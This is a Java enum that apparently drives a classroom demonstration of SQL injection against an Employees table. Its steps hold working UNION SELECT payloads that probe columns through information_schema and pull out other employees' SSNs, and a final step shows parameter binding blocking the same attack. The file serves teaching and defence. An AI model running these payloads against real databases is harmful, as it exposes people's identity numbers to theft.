package org.example;

import java.util.Optional;

enum DemoStep {
    NORMAL(
            "1",
            "Normal lookup",
            "1",
            false,
            "One row — names only"
    ),
    PROVE_UNION(
            "2",
            "Prove UNION works (2 columns)",
            "-1 UNION SELECT 'injected', 'proof' FROM Employees WHERE EmployeeID=1",
            false,
            "Extra row with injected / proof"
    ),
    DISCOVER_COLUMNS(
            "3",
            "Discover column names",
            "-1 UNION SELECT column_name, data_type FROM information_schema.columns "
                    + "WHERE table_schema = DATABASE() AND table_name = 'Employees'",
            false,
            "Column list includes SSN (app never mentioned it)"
    ),
    EXFILTRATE_SSN(
            "4",
            "Exfiltrate another employee's SSN",
            "1 UNION SELECT SSN, LastName FROM Employees WHERE EmployeeID=2",
            false,
            "Two rows — employee 2's SSN appears under the FirstName label"
    ),
    ALL_SSNS(
            "5",
            "All SSNs (optional)",
            "-1 UNION SELECT SSN, LastName FROM Employees",
            false,
            "Multiple SSN / last name pairs"
    ),
    BLOCKED(
            "6",
            "Same attack blocked (safe mode)",
            EXFILTRATE_SSN.payload,
            true,
            "No SSN leak — input bound as one value, not executable SQL"
    );

    private final String choice;
    private final String title;
    private final String payload;
    private final boolean safeMode;
    private final String expected;

    DemoStep(String choice, String title, String payload, boolean safeMode, String expected) {
        this.choice = choice;
        this.title = title;
        this.payload = payload;
        this.safeMode = safeMode;
        this.expected = expected;
    }

    String choice() {
        return choice;
    }

    String title() {
        return title;
    }

    String payload() {
        return payload;
    }

    boolean safeMode() {
        return safeMode;
    }

    String expected() {
        return expected;
    }

    static Optional<DemoStep> fromChoice(String input) {
        for (DemoStep step : values()) {
            if (step.choice.equals(input)) {
                return Optional.of(step);
            }
        }
        return Optional.empty();
    }
}
